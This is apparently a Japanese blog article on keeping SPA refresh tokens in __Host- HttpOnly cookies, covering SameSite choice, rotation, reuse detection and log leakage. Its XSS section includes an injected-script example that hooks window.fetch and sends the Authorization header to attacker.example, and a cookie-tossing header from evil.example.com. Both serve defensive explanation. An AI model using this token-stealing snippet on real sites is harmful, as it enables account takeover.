---
title: "SPA のリフレッシュトークンを HttpOnly Cookie に置く構成の作り方"
emoji: "🍪"
type: "tech"
topics: ["security", "oauth", "cookie", "spa"]
published: false
publication_name: "yumemi_inc"
---

# はじめに

SPA でアクセストークンを使いたいが，リフレッシュトークンは JavaScript に見せたくない。そんなときによく使われるのが，**リフレッシュトークンを HttpOnly Cookie に入れ，アクセストークンだけを SPA のメモリに置く**構成です。

```mermaid
sequenceDiagram
    participant B as ブラウザ（SPA）
    participant A as 認証エンドポイント
    participant R as API

    Note over B: アクセストークン → メモリ<br>リフレッシュトークン → HttpOnly Cookie

    B->>A: POST /auth/refresh<br>Cookie: リフレッシュトークン（ブラウザが自動で付ける）
    A->>A: リフレッシュトークンを検証してローテーション<br>（使用済みならファミリーごと失効）
    A-->>B: 新しいアクセストークン（JSON）<br>Set-Cookie: 新しいリフレッシュトークン
    B->>R: Authorization: Bearer アクセストークン
    R->>R: アクセストークンの署名を検証
    R-->>B: レスポンス
```

ログインでも，認証エンドポイントはユーザーを認証した後に `Set-Cookie` でリフレッシュトークンを渡します。外部の IdP を使う場合は，IdP とのやりとりをこの認証エンドポイントが行い，IdP から受け取ったリフレッシュトークンを Cookie に入れます。**リフレッシュトークンが JavaScript に渡ることは，ログインでもリフレッシュでも一度もありません。**

RFC 10017（OAuth 2.0 for Browser-Based Applications）では Token-Mediating Backend と呼ばれる構成に近く，安全性は「トークンをすべてサーバー側に置く BFF」と「トークンをすべてブラウザに置く構成」の中間とされています。DPoP を使わずに，XSS によるリフレッシュトークンの窃取を防げるのが特徴です。DPoP や BFF との比較は，以下の記事にまとめました。

https://zenn.dev/yumemi_inc/articles/do-you-really-need-dpop

一見単純な構成ですが，Cookie の属性とリフレッシュトークンローテーションには，見落としやすい落とし穴がいくつもあります。この記事では，それらを順に見ていきます。

:::message
自分たちの SPA が，同じ site にある自分たちの API を呼ぶだけなら，アクセストークンを使わずに HttpOnly Cookie のセッション認証で足ります。この構成を選ぶのは，API が別の site にある，各サービスにトークンを自分で検証させたい，といった理由でアクセストークンが要る場合です。
:::

**対象読者: SPA + API の認証構成を設計・実装する立場の方々**

# リフレッシュトークン: `__Host-` + HttpOnly + Secure + SameSite Cookie

リフレッシュトークンは，以下の属性を持つ Cookie に入れます。

```http
# 最初のナビゲーションの時点でログイン状態を判定しない（純粋な SPA）なら Strict
Set-Cookie: __Host-refresh_token=...; Path=/; Secure; HttpOnly; SameSite=Strict; Max-Age=1209600

# SSR で最初のナビゲーションの時点でログイン状態を判定するなら Lax
Set-Cookie: __Host-refresh_token=...; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=1209600
```

| 属性 | 役割 |
|:--|:--|
| `HttpOnly` | JavaScript から読み取れなくする。**XSS でリフレッシュトークンそのものを盗まれない** |
| `Secure` | HTTPS でしか送らない |
| `SameSite=Lax`<br>または<br>`SameSite=Strict` | クロスサイトからの POST などでは送らない（Strict はトップレベルのナビゲーションでも送らない）。CSRF への基本的な対策 |
| `__Host-` プレフィックス | サブドメインからの上書き・注入を防ぐ（後述） |

加えて，リフレッシュエンドポイントでは以下を守ります。

- **POST だけを受け付ける。** Lax はクロスサイトからのトップレベルのナビゲーションの GET でも Cookie を送り，Strict でも同じ site からの GET には送るため
- **`Origin` ヘッダが SPA のオリジンであることを確かめる。** `SameSite` は同じ site のサブドメインからのリクエストを止められないため（後述）

## `SameSite` は Lax と Strict のどちらにするか

Lax と Strict の違いは，外部のリンクから SPA のページを開いたときの**最初のナビゲーションのリクエスト**に Cookie が付くかどうかです。Lax なら付き，Strict なら付きません。

一方，SPA がリフレッシュするのは，SPA のページからの `fetch` です。同じ site からのリクエストなので，外部のリンクから SPA に来た場合でも，ページを開いた後の `fetch` には Lax でも Strict でも Cookie が付きます。

したがって，どちらにするかは**最初のナビゲーションの時点で Cookie を読む必要があるか**，つまり SSR でログイン状態を判定するかどうかで決まります。

| | SSR でログイン状態を判定しない（純粋な SPA） | SSR でログイン状態を判定する |
|:--|:--|:--|
| 選ぶ値 | **Strict** | **Lax** |
| 理由 | 最初のナビゲーションに Cookie が乗らないぶん，露出が減る | Strict では外部のリンクから来たユーザーが未ログインに見えてしまう |

なお，外部の IdP からコールバックで戻ってきたときに読む `state` などの Cookie は，クロスサイトのナビゲーションで読む必要があるので，どちらの場合も別に Lax で設定してください。

:::message alert
**Lax を選ぶ場合の注意**

SSR でログイン状態を判定するということは，**ページの GET リクエストでリフレッシュトークンを読む**ということです。そこで，**SSR ではリフレッシュトークンが有効かどうかを確かめるだけにしてください。** ローテーションもアクセストークンの発行もせず，GET に副作用を持たせません。アクセストークンの取得は，これまでどおり SPA から POST のリフレッシュで行います。
:::

Lax の Cookie はクロスサイトからのトップレベルのナビゲーションでも送られるので，GET でローテーションまでしてしまうと，外部のページのリンク 1 つでローテーションを走らせられるようになります。SSR 用には別のセッション Cookie を用意して，リフレッシュトークンは POST のリフレッシュエンドポイントだけで使う形を保つのも手です。

以降の本文は，Lax と Strict のどちらでも成り立ちます。

## なぜ `__Host-` が必要か

`SameSite` は**オリジンではなく site（登録可能ドメイン）単位**で判定します。そのため，`app.example.com` から見て `evil.example.com` は同じ site であり，`SameSite` はこのサブドメインからの攻撃を何も防ぎません。

特に問題になるのが **Cookie Tossing** です。サブドメインは `Domain=example.com` を付けて，親ドメイン配下全体に有効な同じ名前の Cookie を書き込めます。

```http
# evil.example.com からのレスポンス
Set-Cookie: refresh_token=攻撃者のトークン; Domain=example.com; Path=/auth; Secure; HttpOnly
```

こうされると，以下のようなことが起こり得ます。

- **攻撃者自身のリフレッシュトークンを被害者のブラウザに押し込める。** 被害者は気づかずに攻撃者のアカウントで操作を続け，入力した情報が攻撃者に渡る（Login CSRF の一種）
- **同じ名前の Cookie が複数送られ，サーバーがどちらを使うかが不定になる。** ローテーションと組み合わさると，正規のトークンが再利用と誤判定されて失効する，といった妨害にもつながる

ここで `Path=/auth` と**より長いパスを指定している**点に注目してください。ブラウザは `Path` が長い Cookie を先に送るので[^cookie-order]，攻撃者の Cookie のほうが優先して読まれやすくなります。つまり，**`Path` を絞る対策はこの攻撃に効かないどころか，攻撃者にも同じ手段を与えます。**

`__Host-` プレフィックスを付けた Cookie は，以下の条件をすべて満たすときにしかブラウザに受け付けられません。

- `Secure` 属性がある
- HTTPS のオリジンから設定されている
- `Domain` 属性がない（設定したホストにだけ紐付く）
- `Path=/` である

`Domain` を付けられないので，サブドメインからこの名前の Cookie を書き込む手段がなくなります。

[^cookie-order]: [RFC 6265 Section 5.4](https://www.rfc-editor.org/rfc/rfc6265#section-5.4) では，`Path` が長い Cookie を先に並べることが推奨されています。

:::message
「同じ site 配下のサブドメインはすべて自分たちの管理下にあるので信頼できる」と考えたくなるかもしれません。しかし，DNS レコードの消し忘れによるサブドメイン乗っ取り（dangling CNAME）は現実によく起こります。この前提には頼らないほうが安全です。
:::

## `__Host-` と `Path` 指定はどちらを優先すべきか

`__Host-` を付けると `Path=/` に固定されるので，「リフレッシュトークンはリフレッシュエンドポイントにだけ送りたい」という `Path` による絞り込みとは両立しません。どちらを取るかで迷ったら，**`__Host-` を優先してください。** 2 つは守っているものが違います。

| | 守るもの | 防げる攻撃 |
|:--|:--|:--|
| `__Host-` | Cookie の**完全性**（誰が書き込めるか） | サブドメインからの注入・上書き |
| `Path` 指定 | Cookie の**露出範囲**（どこへ送られるか） | 同じホストの別パスへの送信や，そこでのログへの記録 |

`HttpOnly` と `Secure` がある以上，`Path` を絞って減らせるのは「同じホストの別パスに届き，そこでログに残る」程度のリスクです。これはログで Cookie ヘッダをマスクすれば対処できます。一方で，`__Host-` が守る完全性は `Path` では代わりが利きません。

送信範囲も絞りたいなら，**リフレッシュ専用のホスト（例: `auth.example.com`）に分けてください。** `Path=/` でもそのホストにしか送られないので，両方の利点を得られます。ただし，Safari の ITP は，Cookie を設定するサーバーが SPA と異なるインフラ（IP アドレス）にあると，サーバーが設定した Cookie にも 7 日の上限をかける場合があります。ホストを分けるときは注意してください。

# アクセストークン: JavaScript のメモリ上に置く短命な Bearer トークン

アクセストークンはリフレッシュのレスポンスで JSON として受け取り，**JavaScript の変数にだけ保持します。** `localStorage` や `sessionStorage` には書き込みません。ページを読み込み直したら，Cookie のリフレッシュトークンで取り直します。

```typescript
let accessToken: string | null = null;

async function refresh(): Promise<void> {
    const res = await fetch('/auth/refresh', {
        method: 'POST',
        credentials: 'include',
    });
    if (!res.ok) {
        throw new Error('ログインし直してください');
    }
    // アクセストークンはメモリにだけ置く
    accessToken = (await res.json()).access_token;
}
```

有効期限は **5〜15 分程度**にします。

## メモリ上に置いても XSS からは盗める

「メモリ上に置けば盗めないのだから，有効期限はもっと長くてもよいのでは？」と思うかもしれません。しかし，**メモリ上に置いても XSS からは盗めます。** 変数をクロージャの中に隠して直接読めないようにしても，注入されたスクリプトは同じページで動いているので，`fetch` を差し替えて次の API 呼び出しで送られる `Authorization` ヘッダを横取りできます。

```typescript
// 注入されたスクリプト
const originalFetch = window.fetch;
window.fetch = (input, init) => {
    const auth = new Headers(init?.headers).get('Authorization');
    if (auth !== null) {
        navigator.sendBeacon('https://attacker.example/collect', auth);
    }
    return originalFetch(input, init);
};
```

そもそも，リフレッシュエンドポイントを自分で呼べば新しいアクセストークンを受け取れるので，既存のアクセストークンを読む必要すらありません。

メモリ上に置いて防げるのは，`localStorage` に残ったトークンをまとめて読み出されることや，XSS が起きる前に発行されたトークンを後から読まれることです。**XSS が動いている間に発行されたり使われたりするトークンは，どこに置いても盗まれます。**

アクセストークンの有効期限が決めるのは，**持ち出されたアクセストークンを，XSS が止まった後もどれだけ使い続けられるか**と，**ログアウトや凍結が反映されるまでの遅れ**です。どちらも長いほど悪化するので，短くしておく理由は十分にあります。

## ログアウトしたらアクセストークンはどうするか

アクセストークンは，API がストアを引かずに検証できることの裏返しとして，途中で無効にできません。とはいえ，**通常のログアウトなら，リフレッシュトークンを失効させるだけで十分です。** SPA はログアウト時にメモリのアクセストークンを捨てるので，残るのは「盗まれたアクセストークン」だけで，その被害は有効期限の範囲に収まります。

アカウントの乗っ取りに気づいたときの強制ログアウトや凍結など，**アクセストークンまで即座に無効にしたい**要件があるなら，API はリクエストのたびに失効リストを引くことになります。それはアクセストークンを使う利点を捨てることなので，最初からセッション認証や BFF を選ぶほうが素直です。

# リフレッシュトークンローテーションと再利用検知

リフレッシュのたびに新しいリフレッシュトークンを発行し，古いものを無効にします。さらに，**無効にしたはずのトークンが再び使われたら，同じログインから派生したトークン（トークンファミリー）をまとめて失効させます。**

```typescript
async function rotate(presented: string): Promise<Tokens> {
    const token = await findRefreshToken(presented);
    if (token === null) {
        throw new Unauthorized();
    }
    if (token.usedAt !== null) {
        // 使用済みのトークンが再び提示された
        // 正規ユーザーと攻撃者のどちらが先に使ったかは分からないので，ファミリーごと失効させる
        await revokeFamily(token.familyId);
        throw new Unauthorized();
    }
    await markAsUsed(token);
    return issueTokens(token.familyId);
}
```

Cookie に置いたリフレッシュトークンは XSS からは読めませんが，ログなど別の経路から漏れることはあります。ローテーションしておけば，**攻撃者と正規ユーザーの両方が使った時点で検知でき，それ以降の被害を止められます。** 逆に言えば，正規ユーザーが戻ってこなければ検知できないので，アイドルタイムアウトも併せて設定します。

ローテーションは**リフレッシュのたびに**行うので，その頻度はリフレッシュの頻度と同じです。アクセストークンをメモリにしか置かないので，有効期限が切れるたびに加えて，**ページを読み込み直すたび，タブを開くたび**にもリフレッシュが走ります。アクティブなユーザーなら，数分に 1 回以上ローテーションするのも普通です。

OAuth 2.0 のセキュリティベストプラクティスである RFC 9700 も，公開クライアントのリフレッシュトークンには「**送信者制約（DPoP など）をかける**」か「**ローテーションする**」のどちらかを求めています[^rfc9700]。

[^rfc9700]: [RFC 9700 Section 2.2.2](https://www.rfc-editor.org/rfc/rfc9700#section-2.2.2): "Refresh tokens for public clients MUST be sender-constrained or use refresh token rotation as described in Section 4.14."

ただし，ローテーションには実装上の落とし穴が 2 つあります。

## 落とし穴 1: 確認と更新をアトミックに行う

上のコードのように「使用済みかを確かめる」と「使用済みにする」を別々に行うと，同時に届いた 2 つのリクエストがどちらも確認を通り抜け，1 つのトークンから 2 組のトークンが発行されてしまいます。

1 回の `UPDATE` で確認と更新を済ませ，更新件数が 0 件なら使用済みとして扱ってください。

```sql
-- 未使用のときだけ使用済みにする
-- 更新件数が 0 件なら，すでに使用済み
UPDATE refresh_tokens
SET used_at = CURRENT_TIMESTAMP
WHERE id = ?
    AND used_at IS NULL;
```

## 落とし穴 2: 正規の同時リフレッシュを再利用と誤検知しない

再利用検知は，「使用済みのトークンが提示された＝盗まれた」とみなします。しかし，正規のユーザーでも使用済みのトークンを提示してしまう場面があります。

- **複数のタブがほぼ同時にリフレッシュする。** どちらのタブも同じ Cookie を送るので，後から届いたほうは使用済みのトークンを提示したことになる
- **リフレッシュのレスポンスが届かずに再送する。** サーバーではローテーションが済んでいるのに，ブラウザには新しい Cookie が保存されていないので，再送は使用済みのトークンを提示することになる

どちらも再利用と判定されてファミリーごと失効し，正規のユーザーがログアウトさせられます。前述のとおりローテーションは頻繁に走るので，これは現実によく起こります。対策は 2 つあり，両方を組み合わせるのがおすすめです。

### クライアント側: Web Locks API でタブ間のリフレッシュを直列化する

Web Locks API を使うと，同じオリジンのタブ間で 1 つのロックを共有できます。リフレッシュをロックの中で行えば，複数のタブが同時にリフレッシュすることはなくなります。

```typescript
async function refresh(): Promise<void> {
    // 同じオリジンのタブ間で，リフレッシュを 1 つずつ順番に実行する
    await navigator.locks.request('token-refresh', async () => {
        const res = await fetch('/auth/refresh', {
            method: 'POST',
            credentials: 'include',
        });
        if (!res.ok) {
            throw new Error('ログインし直してください');
        }
        accessToken = (await res.json()).access_token;
    });
}
```

先にロックを取ったタブのレスポンスで `Set-Cookie` が反映されてから，次のタブのリクエストが送られます。後のタブは新しいリフレッシュトークンを送ることになるので，再利用とは判定されません。アクセストークンはタブごとのメモリにあるので，後のタブもリフレッシュ自体は行います。

### サーバー側: 使用済みになった直後の短い猶予期間を設ける

Web Locks API はレスポンスが届かなかったときの再送までは防げないので，サーバー側でも，**使用済みになってから数秒以内の再提示は再利用とみなさない**猶予期間を設けます。

```typescript
// 使用済みになってからこの時間内の再提示は，正規の再送とみなす
const REUSE_GRACE_PERIOD_MS = 5_000;

async function rotate(presented: string): Promise<Tokens> {
    const token = await findRefreshToken(presented);
    if (token === null) {
        throw new Unauthorized();
    }
    // 未使用のときだけアトミックに使用済みにする（落とし穴 1）
    if (await markAsUsedIfUnused(token.id)) {
        return issueTokens(token.familyId);
    }
    // ここに来たら使用済み
    const usedAt = await findUsedAt(token.id);
    if (Date.now() - usedAt.getTime() < REUSE_GRACE_PERIOD_MS) {
        // 使用済みになった直後なので，同時リフレッシュや再送とみなして失効させない
        return issueTokens(token.familyId);
    }
    // 猶予期間を過ぎた再提示は，盗まれたものとみなしてファミリーごと失効させる
    await revokeFamily(token.familyId);
    throw new Unauthorized();
}
```

猶予期間の間は，攻撃者による再提示も見逃すことになります。また，猶予期間中に発行したトークンと，最初の提示で発行したトークンの両方が有効なまま残ります。**猶予期間は数秒程度にとどめてください。**

# ログからの漏洩に備える

HttpOnly Cookie は XSS からリフレッシュトークンを守りますが，**リバースプロキシ，APM，アクセスログなどに `Cookie` ヘッダが記録される**経路は守りません。`__Host-` で `Path=/` に固定しているなら，リフレッシュエンドポイント以外へのリクエストにも Cookie が付いて送られるので，ログに残る機会は増えます。

ログから持ち出されたリフレッシュトークンは Bearer なので，そのまま使えます。ローテーションの再利用検知が働くのは，攻撃者と正規ユーザーの両方がそのトークンを使った後です。正規ユーザーより先に使われると，正規ユーザーのほうが再利用者として弾かれることにもなります。

以下で露出を減らしてください。

- **ログで `Cookie` ヘッダをマスクする**
- **リフレッシュ専用のホストに分け，リフレッシュトークンがそれ以外へのリクエストに乗らないようにする**
- **有効期限と，使われないまま放置できる時間（アイドルタイムアウト）を短くする**

これらは漏洩の機会と時間を減らす運用上の対策で，ゼロにはなりません。すべてのプロキシや APM でマスクを正しく設定し続ける必要があり，設定の漏れは普段の動作に現れません。

# この構成が成り立つ条件

この構成は，**認証エンドポイントが SPA と同じ site にある**ことを前提にしています。API のほうは `Authorization` ヘッダで認証するので，別の site にあっても構いません。

認証エンドポイントが別の site にあると，SPA からのリフレッシュはクロスサイトのリクエストになり，`SameSite` が Lax でも Strict でも，Cookie はそもそも送られません。`SameSite=None` にしてもサードパーティ Cookie として扱われ，Safari はブロックし，Firefox はトップレベルのサイトごとに分離します。当てにできる仕組みではありません。

# まとめ

- **リフレッシュトークンを HttpOnly Cookie に置けば，DPoP を使わずに XSS によるリフレッシュトークンの窃取を防げる**
- **Cookie には `__Host-`，`HttpOnly`，`Secure`，`SameSite` を付ける。** `SameSite` は，SSR でログイン状態を判定しないなら Strict，判定するなら Lax
- **`SameSite` は site 単位なので，サブドメインからの攻撃は `__Host-` と `Origin` の確認で防ぐ。** `Path` を絞るより `__Host-` を優先する
- **Lax を選ぶなら，SSR ではリフレッシュトークンを確かめるだけにして，GET に副作用を持たせない**
- **アクセストークンはメモリに置いても XSS から盗めるので，有効期限は短く保つ**
- **ローテーションは，確認と更新をアトミックに行い，Web Locks API と短い猶予期間で正規の同時リフレッシュを誤検知しないようにする**
- **ログからの漏洩は HttpOnly では防げないので，マスク，ホストの分離，短い有効期限で備える**
- **認証エンドポイントが別の site にあるなら，この構成は使えない**

https://www.rfc-editor.org/rfc/rfc9700

https://www.rfc-editor.org/rfc/rfc10017

https://datatracker.ietf.org/doc/html/draft-ietf-httpbis-rfc6265bis
